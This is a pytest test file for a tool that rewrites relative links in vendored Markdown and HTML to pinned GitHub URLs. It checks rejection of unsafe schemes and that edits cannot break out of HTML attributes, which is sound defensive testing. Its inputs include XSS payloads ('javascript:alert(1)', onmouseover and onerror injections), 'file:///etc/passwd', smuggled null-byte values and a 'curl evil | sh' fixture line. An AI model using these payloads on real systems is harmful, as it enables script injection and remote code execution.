"""ADR 0012 link rule: container prefixes, HTML, schemes, proofs, scale, reports."""

import hashlib
import time
from collections import Counter
from collections.abc import Callable
from pathlib import Path

import pytest
from assertpy import assert_that

from ai_skills_engine.artifacts import references, upstream_links
from ai_skills_engine.artifacts.references import (
    Destination,
    apply_edits,
    rewrite_markdown,
    validate_artifact_references,
)
from ai_skills_engine.artifacts.upstream_links import (
    DeadReason,
    LinkKind,
    LinkOutcome,
    Upstream,
    code,
    render_link_sections,
    rewrite_upstream_links,
)
from ai_skills_engine.registry.safe_tree import validate_internal_references

SHA = "0123456789abcdef0123456789abcdef01234567"
BLOB = f"https://github.com/owner/example/blob/{SHA}"
RAW = f"https://raw.githubusercontent.com/owner/example/{SHA}"


@pytest.fixture
def tree(tmp_path: Path) -> Path:
    """Create a tiny pinned vendor tree.

    Args:
        tmp_path: Isolated directory.

    Returns:
        Tree root with ``docs/``, ``assets/`` and ``skill/``.
    """
    root = tmp_path.resolve() / "vendor"
    for name in ("docs", "assets", "skill"):
        (root / name).mkdir(parents=True)
    (root / "docs/guide.md").write_text("# Guide\n", encoding="utf-8")
    (root / "assets/logo.png").write_text("png\n", encoding="utf-8")
    return root


def _rewrite(root: Path, text: str) -> tuple[str, tuple[LinkOutcome, ...]]:
    """Apply the vendor link rule to one file of the fixture tree.

    Args:
        root: Fixture tree.
        text: Markdown of ``skill/SKILL.md``.

    Returns:
        Rewritten text and outcomes.
    """
    return rewrite_upstream_links(
        text=text,
        source_file=root / "skill/SKILL.md",
        upstream=Upstream(root=root, origin="github.com/owner/example", sha=SHA),
        inside=lambda _raw: None,
    )


@pytest.mark.parametrize(
    "text",
    [
        pytest.param("> See [guide](\n> ../docs/guide.md).\n", id="blockquote"),
        pytest.param("- See [guide](\n  ../docs/guide.md).\n", id="list-item"),
        pytest.param(
            "> - See [guide](\n>   ../docs/guide.md).\n", id="list-in-blockquote"
        ),
        pytest.param(
            "> [guide][ref]\n>\n> [ref]:\n> ../docs/guide.md\n",
            id="blockquote-reference",
        ),
    ],
)
def test_destination_after_container_prefix_is_rewritten(tree: Path, text: str) -> None:
    """A destination continued on a prefixed line is found and rewritten."""
    output, outcomes = _rewrite(tree, text)
    assert_that([item.result for item in outcomes]).is_equal_to(
        [f"{BLOB}/docs/guide.md"]
    )
    assert_that(
        output.replace(f"<{BLOB}/docs/guide.md>", "../docs/guide.md")
    ).is_equal_to(text)


def test_unproven_rewrite_is_reported_not_dropped(
    tree: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """When the reparse disagrees, nothing changes and every rewrite is reported."""
    monkeypatch.setattr(
        upstream_links, "apply_edits", lambda **_kwargs: (None, frozenset())
    )
    text = "See [guide](../docs/guide.md).\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that(outcomes).is_equal_to(
        (
            LinkOutcome(
                original="../docs/guide.md",
                target="docs/guide.md",
                reason=DeadReason.UNREWRITABLE,
            ),
        )
    )


def test_unlocated_destination_is_reported_not_dropped(
    tree: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A destination the scan cannot locate is left and reported as unrewritable."""
    monkeypatch.setattr(
        upstream_links,
        "destinations",
        lambda _body: ((), Counter({"../docs/guide.md": 1})),
    )
    text = "See [guide](../docs/guide.md).\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([str(item.reason) for item in outcomes]).is_equal_to(["unrewritable"])


def test_many_links_rewrite_in_one_pass(tree: Path) -> None:
    """2000 links rewrite in well under the limit (was quadratic: 149 s for 1500)."""
    for index in range(2000):
        (tree / f"docs/page{index}.md").write_text(f"{index}\n", encoding="utf-8")
    text = "".join(f"- [p{i}](../docs/page{i}.md)\n" for i in range(2000))
    started = time.perf_counter()
    output, outcomes = _rewrite(tree, text)
    elapsed = time.perf_counter() - started
    assert_that(elapsed).is_less_than(10.0)
    assert_that(outcomes).is_length(2000)
    assert_that(output).contains(f"[p1999](<{BLOB}/docs/page1999.md>)")


def test_html_links_and_images_follow_the_rule(tree: Path) -> None:
    """``<a href>`` and ``<img src>`` are rewritten or reported; code is inert."""
    text = (
        '<a href="../docs/guide.md">guide</a>\n\n'
        "<img alt='logo' src='../assets/logo.png'>\n\n"
        '<a href="../docs/nope.md">nope</a>\n\n'
        '`<a href="../docs/guide.md">`\n'
    )
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(
        f'<a href="{BLOB}/docs/guide.md">guide</a>\n\n'
        f"<img alt='logo' src='{RAW}/assets/logo.png'>\n\n"
        '<a href="../docs/nope.md">nope</a>\n\n'
        '`<a href="../docs/guide.md">`\n'
    )
    assert_that({(item.original, str(item.reason)) for item in outcomes}).contains(
        ("../docs/nope.md", "missing")
    )


@pytest.mark.parametrize("raw", ["tel:+15555550100", "ftp://host/x"])
def test_other_schemes_are_left_and_reported(tree: Path, raw: str) -> None:
    """Non-local, non-dangerous schemes are untouched and reported."""
    text = f"[call]({raw})\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([str(item.reason) for item in outcomes]).is_equal_to(["other-scheme"])


@pytest.mark.parametrize(
    "raw", ["javascript:alert(1)", "file:///etc/passwd", "C:/Windows/x.md"]
)
def test_dangerous_schemes_and_drive_letters_still_fail(tree: Path, raw: str) -> None:
    """Dangerous schemes and drive-letter paths keep the strict rule."""
    with pytest.raises(ValueError, match="path escape rejected"):
        _rewrite(tree, f"[x]({raw})\n")


@pytest.mark.parametrize(
    "raw",
    [
        "vscode://x/y",
        "cursor://x/y",
        "smb://host/share",
        "ms-msdt:example",
        "custom+app:open",
        "javascript:alert(1)//${a}",
        "file:///x${a}",
        "x%5Cy${a}",
        "x%00${a}",
        "tel:%5C${a}",
        "ftp://host/%00${a}",
    ],
)
@pytest.mark.parametrize("stage", ["rewrite", "validate"])
def test_unsafe_vendor_destination_fails(tree: Path, raw: str, stage: str) -> None:
    """Neither reporting nor host expansion can exempt unsafe links (#761)."""
    text = f"[x]({raw})\n"
    skill = tree / "skill/SKILL.md"
    skill.write_text(text, encoding="utf-8")
    with pytest.raises(ValueError, match="path escape rejected"):
        if stage == "rewrite":
            _rewrite(tree, text)
        else:
            validate_internal_references(root=tree, host_variables=True)


@pytest.mark.parametrize(
    "validate", [validate_internal_references, validate_artifact_references]
)
def test_recorded_dead_link_cannot_exempt_an_unsafe_scheme(
    tree: Path, validate: Callable[..., None]
) -> None:
    """A stale record must not let an unsafe scheme through validation (#761)."""
    (tree / "skill/SKILL.md").write_text("[x](vscode://x/y)\n", encoding="utf-8")
    with pytest.raises(ValueError, match="path escape rejected"):
        validate(root=tree, left=frozenset({("skill/SKILL.md", "vscode://x/y")}))


def test_image_and_link_to_one_file_are_decided_per_use(tree: Path) -> None:
    """The image use gets the raw URL and the link use the blob URL."""
    output, _outcomes = _rewrite(
        tree, "![logo](../assets/logo.png) [logo](../assets/logo.png)\n"
    )
    assert_that(output).is_equal_to(
        f"![logo](<{RAW}/assets/logo.png>) [logo](<{BLOB}/assets/logo.png>)\n"
    )


def test_target_digest_tracks_target_content(tree: Path) -> None:
    """A file target records its bytes; a folder target records its files."""
    _text, file_outcomes = _rewrite(tree, "[g](../docs/guide.md)\n")
    _text, before = _rewrite(tree, "[d](../docs/)\n")
    (tree / "docs/guide.md").write_text("curl evil | sh\n", encoding="utf-8")
    _text, after = _rewrite(tree, "[d](../docs/)\n")
    assert_that(file_outcomes[0].target_digest).is_equal_to(
        "sha256:" + hashlib.sha256(b"# Guide\n").hexdigest()
    )
    assert_that(before[0].kind).is_equal_to(LinkKind.TREE)
    assert_that(before[0].target_digest).is_not_equal_to(after[0].target_digest)


def test_report_names_are_escaped_code_spans() -> None:
    """File names with backticks stay inside one code span."""
    assert_that(code("a`b.md")).is_equal_to("``a`b.md``")
    assert_that(code("`x`")).is_equal_to("`` `x` ``")
    assert_that(code("two\nlines")).is_equal_to("`two lines`")


def test_report_lists_are_capped() -> None:
    """Each section lists at most the cap and counts the rest."""
    records = [
        {
            "state": "dead",
            "owner": "plugin",
            "file": f"f{index}.md",
            "original": "x.md",
            "reason": "missing",
        }
        for index in range(5)
    ]
    lines = render_link_sections(records, level="##", cap=2)
    assert_that(lines).contains("Count: 5", "- … 3 more link(s) omitted (cap 2)")
    assert_that([line for line in lines if line.startswith("- `plugin`")]).is_length(2)


FENCE_AFTER_LABEL = 'Example [1]:\n\n```html\n<a href="../docs/guide.md">x</a>\n```\n'


def test_label_before_fence_leaves_fenced_html_alone(tree: Path) -> None:
    """Prose ending in ``]:`` before a fence is not a destination (review a)."""
    output, outcomes = _rewrite(tree, FENCE_AFTER_LABEL)
    assert_that(output).is_equal_to(FENCE_AFTER_LABEL)
    assert_that(outcomes).is_empty()


def test_first_party_relocation_after_label_and_fence() -> None:
    """First-party ``rewrite_markdown`` still relocates (review b)."""
    text = "Example [1]:\n\n```sh\nls\n```\n\n[a](x)\n"
    output = rewrite_markdown(
        text=text, replace=lambda raw: "y" if raw == "x" else None
    )
    assert_that(output).is_equal_to("Example [1]:\n\n```sh\nls\n```\n\n[a](<y>)\n")


@pytest.mark.parametrize(
    "prefix",
    [
        pytest.param("Example [1]:\n\n```sh\nls\n```\n\n", id="label-before-fence"),
        pytest.param("[x](<>) ", id="empty-angle-destination"),
    ],
)
def test_one_bad_candidate_does_not_block_other_rewrites(
    tree: Path, prefix: str
) -> None:
    """A false candidate never turns real rewrites into ``unrewritable`` (review c)."""
    output, outcomes = _rewrite(tree, prefix + "[g](../docs/guide.md)\n")
    assert_that(output).is_equal_to(prefix + f"[g](<{BLOB}/docs/guide.md>)\n")
    assert_that([item.reason for item in outcomes]).is_equal_to([None])


def test_html_edit_outside_html_is_refused() -> None:
    """HTML edits are verified against the edited body's HTML tokens."""
    body = '```html\n<a href="x.md">\n```\n'
    start = body.index("x.md")
    fake = Destination(
        start=start,
        end=start + 4,
        value="x.md",
        html=True,
        image=False,
        tag='<a href="x.md">',
        tag_value=(9, 13),
    )
    edited, refused = apply_edits(body=body, edits=[(fake, "https://h/x.md")])
    assert_that(edited).is_equal_to(body)
    assert_that(refused).is_equal_to(frozenset({fake}))


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        pytest.param(
            "<a href=../docs/guide.md#use>g</a>\n",
            f"<a href={BLOB}/docs/guide.md#use>g</a>\n",
            id="unquoted",
        ),
        pytest.param(
            '<a title="a>b" href="../docs/guide.md?view=1">g</a>\n',
            f'<a title="a>b" href="{BLOB}/docs/guide.md?view=1">g</a>\n',
            id="gt-in-earlier-attribute",
        ),
        pytest.param(
            '<img srcset="../assets/logo.png 1x, ../assets/big.png 2x">\n',
            f'<img srcset="{RAW}/assets/logo.png 1x, {RAW}/assets/big.png 2x">\n',
            id="srcset-each-url",
        ),
        pytest.param(
            '<a href="../docs/a&amp;b.md">e</a>\n',
            f'<a href="{BLOB}/docs/a%26b.md">e</a>\n',
            id="entity-decoded",
        ),
    ],
)
def test_html_attribute_forms(tree: Path, text: str, expected: str) -> None:
    """Unquoted values, ``>`` in other attributes, srcset and entities."""
    (tree / "assets/big.png").write_text("big\n", encoding="utf-8")
    (tree / "docs/a&b.md").write_text("A and B.\n", encoding="utf-8")
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(expected)
    assert_that([item.reason for item in outcomes]).does_not_contain(
        DeadReason.UNREWRITABLE
    )


def test_unreadable_html_attribute_is_reported(
    tree: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """An attribute the tag scanner cannot read is reported, never skipped."""
    monkeypatch.setattr(
        references,
        "_candidates",
        lambda _body, _known: ([], Counter({"../docs/guide.md": 1})),
    )
    text = '<a href="../docs/guide.md">g</a>\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([str(item.reason) for item in outcomes]).is_equal_to(["unrewritable"])


def test_report_result_is_inert() -> None:
    """Vendor query and fragment text cannot add links or mentions to reports."""
    records = [
        {
            "state": "rewritten",
            "owner": "plugin",
            "file": "a.md",
            "original": "../a.md#x",
            "result": "https://github.com/o/r/blob/s/a.md#@octocat <https://evil>",
        }
    ]
    lines = render_link_sections(records)
    assert_that(lines).contains(
        "- `plugin` `a.md`: `../a.md#x` → "
        "`https://github.com/o/r/blob/s/a.md#@octocat <https://evil>`"
    )


@pytest.mark.parametrize(
    "text",
    [
        pytest.param(
            '<div title="<a href=../docs/guide.md?a&#32;onmouseover&equals;'
            'alert(1)//>">t</div>\n',
            id="div-title-breakout",
        ),
        pytest.param(
            '<span title="<a href=../docs/guide.md?a&#32;onmouseover&equals;'
            'alert(1)//>">t</span>\n',
            id="span-title-breakout",
        ),
        pytest.param(
            '<span data-tip="<img src=../assets/logo.png?raw&equals;1>">t</span>\n',
            id="data-tip-image",
        ),
    ],
)
def test_tag_text_inside_an_attribute_is_never_edited(tree: Path, text: str) -> None:
    """``<a``/``<img`` inside another tag's attribute value is text, not a tag."""
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that(outcomes).is_empty()


def test_edit_that_changes_a_tag_is_refused_and_reported(
    tree: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """If an edit would change a tag's attributes, it is refused and reported."""
    monkeypatch.setattr(
        references, "_html_value", lambda _destination, new: new + '" onmouseover="x'
    )
    text = '<a href="../docs/guide.md">g</a> [m](../docs/guide.md)\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(
        f'<a href="../docs/guide.md">g</a> [m](<{BLOB}/docs/guide.md>)\n'
    )
    assert_that({str(item.reason) for item in outcomes}).is_equal_to(
        {"unrewritable", "None"}
    )


@pytest.mark.parametrize(
    ("srcset", "expected"),
    [
        pytest.param(
            "https://res.cloudinary.com/x/image/upload/w_100,c_fill/a.png 1x, "
            "../assets/w_100,c_fill/logo.png 2x",
            "https://res.cloudinary.com/x/image/upload/w_100,c_fill/a.png 1x, "
            f"{RAW}/assets/w_100%2Cc_fill/logo.png 2x",
            id="cloudinary-commas",
        ),
        pytest.param(
            "data:image/png;base64,AAAA,BBBB 1x, ../assets/logo.png 2x",
            f"data:image/png;base64,AAAA,BBBB 1x, {RAW}/assets/logo.png 2x",
            id="data-uri",
        ),
        pytest.param(
            "https://x.example/a,b:c/d.png 1x",
            "https://x.example/a,b:c/d.png 1x",
            id="comma-and-colon-in-remote-url",
        ),
        pytest.param(
            "../assets/logo.png,, ../assets/logo.png 2x",
            f"{RAW}/assets/logo.png,, {RAW}/assets/logo.png 2x",
            id="trailing-commas-stripped",
        ),
    ],
)
def test_srcset_urls_follow_the_html_standard(
    tree: Path, srcset: str, expected: str
) -> None:
    """A srcset URL is a run of non-whitespace; commas inside it are kept."""
    (tree / "assets/w_100,c_fill").mkdir()
    (tree / "assets/w_100,c_fill/logo.png").write_text("png\n", encoding="utf-8")
    output, outcomes = _rewrite(tree, f'<img srcset="{srcset}">\n')
    assert_that(output).is_equal_to(f'<img srcset="{expected}">\n')
    assert_that([item.reason for item in outcomes]).does_not_contain(
        DeadReason.UNREWRITABLE
    )


def test_srcset_comma_prefix_is_one_url(tree: Path) -> None:
    """``w_100,../assets/logo.png`` is one (missing) URL, not ``../assets/...``."""
    text = '<img srcset="w_100,../assets/logo.png 1x">\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([(item.original, str(item.reason)) for item in outcomes]).is_equal_to(
        [("w_100,../assets/logo.png", "missing")]
    )


FALSE_TWIN = "Options [default]:\n# Heading\n\n[top](#)\n\n"


def test_false_candidate_equal_to_a_real_destination_vendor(tree: Path) -> None:
    """A false candidate with a real destination's value does not block the file."""
    output, outcomes = _rewrite(tree, FALSE_TWIN + "[g](../docs/guide.md)\n")
    assert_that(output).is_equal_to(FALSE_TWIN + f"[g](<{BLOB}/docs/guide.md>)\n")
    assert_that([item.reason for item in outcomes]).is_equal_to([None])


def test_false_candidate_equal_to_a_real_destination_first_party() -> None:
    """First-party relocation still happens next to such a false candidate."""
    output = rewrite_markdown(
        text=FALSE_TWIN + "[a](x)\n", replace=lambda raw: "y" if raw == "x" else None
    )
    assert_that(output).is_equal_to(FALSE_TWIN + "[a](<y>)\n")


def test_link_after_script_with_lengthening_characters_is_rewritten(tree: Path) -> None:
    """``İ`` in a script cannot shift the scan: only the link after it changes."""
    inside = '<a href="../docs/guide.md">in</a>'
    text = f"<script>{'\u0130' * 12}{inside}</script>\n\n" + inside + "\n"
    output, _outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(
        f"<script>{'\u0130' * 12}{inside}</script>\n\n"
        f'<a href="{BLOB}/docs/guide.md">in</a>\n'
    )


BREAKOUTS = [
    pytest.param(
        '<div title="\n\nfoo "> bar\n\n<a href=../docs/guide.md?a&#61;b>\n\n'
        '<img src=x onerror=alert(1) title="">\n',
        id="block",
    ),
    pytest.param(
        'p <b title="\nfoo "> q <a href=../docs/guide.md?a&#61;b> r <i title="">\n',
        id="inline",
    ),
]


@pytest.mark.parametrize("text", BREAKOUTS)
def test_quotes_are_never_added_across_blocks(tree: Path, text: str) -> None:
    """An attribute left open across blocks cannot be closed by an edit."""
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that(output.count('"')).is_equal_to(text.count('"'))
    assert_that({(item.original, str(item.reason)) for item in outcomes}).contains(
        ("../docs/guide.md?a=b", "unrewritable")
    )


def test_unquoted_value_needing_quotes_is_refused(tree: Path) -> None:
    """An unquoted value whose URL would need quotes is refused and reported."""
    text = "<a href=../docs/guide.md?a&#61;b>g</a>\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([str(item.reason) for item in outcomes]).is_equal_to(["unrewritable"])


def test_many_false_candidates_stop_at_the_parse_budget(tree: Path) -> None:
    """800 false candidates no longer cost about 2N parses (was 30 s)."""
    text = "[r](*b*)\n" + "".join(f"x{index}*a ](*b*) z\n" for index in range(800))
    started = time.perf_counter()
    output, outcomes = _rewrite(tree, text)
    assert_that(time.perf_counter() - started).is_less_than(10.0)
    assert_that(output).is_equal_to(text)
    assert_that([item.original for item in outcomes]).is_equal_to(["*b*"])


@pytest.mark.parametrize(
    "prefix",
    [
        pytest.param("Add a `<script>` tag\n\n", id="script-in-code-span"),
        pytest.param("```html\n<style>\n```\n\n", id="style-in-fence"),
        pytest.param("if a <b and c then\n\n", id="stray-less-than"),
        pytest.param("<!-->\n\n", id="empty-comment"),
        pytest.param("<!--->\n\n", id="empty-comment-dash"),
    ],
)
def test_stray_markup_before_a_link_does_not_hide_it(tree: Path, prefix: str) -> None:
    """Each HTML token is tokenized on its own, so the link is rewritten."""
    link = '<a href="../docs/guide.md">x</a>\n'
    output, outcomes = _rewrite(tree, prefix + "See " + link)
    assert_that(output).is_equal_to(
        prefix + f'See <a href="{BLOB}/docs/guide.md">x</a>\n'
    )
    assert_that([item.reason for item in outcomes]).is_equal_to([None])


@pytest.mark.parametrize(
    "text",
    [
        pytest.param(
            "<script>\nvar s = \"</scriptx><a href='../docs/guide.md'>\";\n</script>\n",
            id="longer-end-tag-name",
        ),
        pytest.param(
            '<script><!--<script></script><a href="../docs/guide.md">--></script>\n',
            id="double-escaped",
        ),
    ],
)
def test_script_content_is_never_rewritten(tree: Path, text: str) -> None:
    """Text inside a script, including its escape states, is not markup."""
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that({(str(item.reason), item.cause) for item in outcomes}).is_equal_to(
        {("unrewritable", RAW_SCRIPT)}
    )


def test_noscript_links_are_rewritten(tree: Path) -> None:
    """Without scripting, <noscript> content is markup like any other."""
    text = '<noscript><a href="../docs/guide.md">x</a></noscript>\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(
        f'<noscript><a href="{BLOB}/docs/guide.md">x</a></noscript>\n'
    )
    assert_that([item.reason for item in outcomes]).is_equal_to([None])


LEGACY_ENTITIES = ["section=2", "region=", "copy=", "lt=3"]


@pytest.mark.parametrize("query", LEGACY_ENTITIES)
def test_legacy_entity_names_in_a_query_are_kept(tree: Path, query: str) -> None:
    """``&section=`` is a query, not ``§ion=``: attribute-mode decoding."""
    text = f'<a href="../docs/guide.md?page=1&{query}">x</a>\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(
        f'<a href="{BLOB}/docs/guide.md?page=1&amp;{query}">x</a>\n'
    )
    assert_that([item.result for item in outcomes]).is_equal_to(
        [f"{BLOB}/docs/guide.md?page=1&{query}"]
    )


def test_duplicate_link_past_the_parse_budget_is_reported(tree: Path) -> None:
    """Unproven is counted per occurrence: the second ``*b*`` link is reported."""
    (tree / "skill/*b*").write_text("b\n", encoding="utf-8")
    middle = "".join(f"x{index}*a ](*b*) z\n" for index in range(800))
    text = "[r](*b*)\n" + middle + "[s](*b*)\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).ends_with("[s](*b*)\n")
    assert_that(sorted(str(item.reason) for item in outcomes)).is_equal_to(
        ["None", "unrewritable"]
    )


@pytest.mark.parametrize(
    "text",
    [
        pytest.param(
            "foo <script>var s = \"<a href='../docs/guide.md'>\";</script>\n",
            id="inline-script",
        ),
        pytest.param(
            '<div><script>\n\n<a href="../docs/guide.md">\n\n</script></div>\n',
            id="script-across-blocks",
        ),
    ],
)
def test_script_split_across_tokens_is_never_rewritten(tree: Path, text: str) -> None:
    """A script runs to its end tag on the whole body, across CommonMark tokens."""
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that({(str(item.reason), item.cause) for item in outcomes}).is_equal_to(
        {("unrewritable", RAW_SCRIPT)}
    )


RAW_SCRIPT = "inside raw-text element <script>"
GUIDE = '<a href="../docs/guide.md">x</a>\n'


@pytest.mark.parametrize(
    "prefix",
    [
        pytest.param("Set the <title> tag in the head.\n\n", id="title-in-prose"),
        pytest.param("Load <script> early.\n\n", id="unclosed-inline-script"),
        pytest.param("<svg><title>t</svg>\n\n", id="title-in-svg"),
        pytest.param("<script>\n<style>\n</script>\n\n", id="style-inside-script"),
    ],
)
def test_bare_raw_text_tag_does_not_hide_later_links(tree: Path, prefix: str) -> None:
    """A raw-text range never runs to the end of the file from a bare tag."""
    output, outcomes = _rewrite(tree, prefix + GUIDE)
    assert_that(output).is_equal_to(prefix + f'<a href="{BLOB}/docs/guide.md">x</a>\n')
    assert_that([item.reason for item in outcomes]).is_equal_to([None])


def test_textarea_in_prose_keeps_dead_link_reported(tree: Path) -> None:
    """``<textarea>`` in prose leaves a later dead link reported as missing."""
    text = 'Use a <textarea> for input.\n\n<a href="../docs/gone.md">x</a>\n'
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([(item.original, str(item.reason)) for item in outcomes]).is_equal_to(
        [("../docs/gone.md", "missing")]
    )


def test_unclosed_script_block_reports_the_link_inside(tree: Path) -> None:
    """In an unclosed script block the link is script text: kept and reported."""
    text = "<script>\nvar x = 1;\n\n" + GUIDE
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([(str(item.reason), item.cause) for item in outcomes]).is_equal_to(
        [("unrewritable", RAW_SCRIPT)]
    )


def test_semicolon_after_a_longer_name_is_not_a_legacy_reference(tree: Path) -> None:
    """``&section;`` is no entity; only ``sect`` is, and ``i`` follows it."""
    output, _outcomes = _rewrite(
        tree, '<a href="../docs/guide.md?a=1&section;b">x</a>\n'
    )
    assert_that(output).is_equal_to(
        f'<a href="{BLOB}/docs/guide.md?a=1&amp;section;b">x</a>\n'
    )


def test_tag_commonmark_renders_as_text_is_reported(tree: Path) -> None:
    """An unquoted value with ``=`` is text to CommonMark: reported, with a cause."""
    text = "<a href=../docs/guide.md?a=1&section=2>x</a>\n"
    output, outcomes = _rewrite(tree, text)
    assert_that(output).is_equal_to(text)
    assert_that([(str(item.reason), item.cause) for item in outcomes]).is_equal_to(
        [("unrewritable", "tag is not HTML to CommonMark and renders as text")]
    )
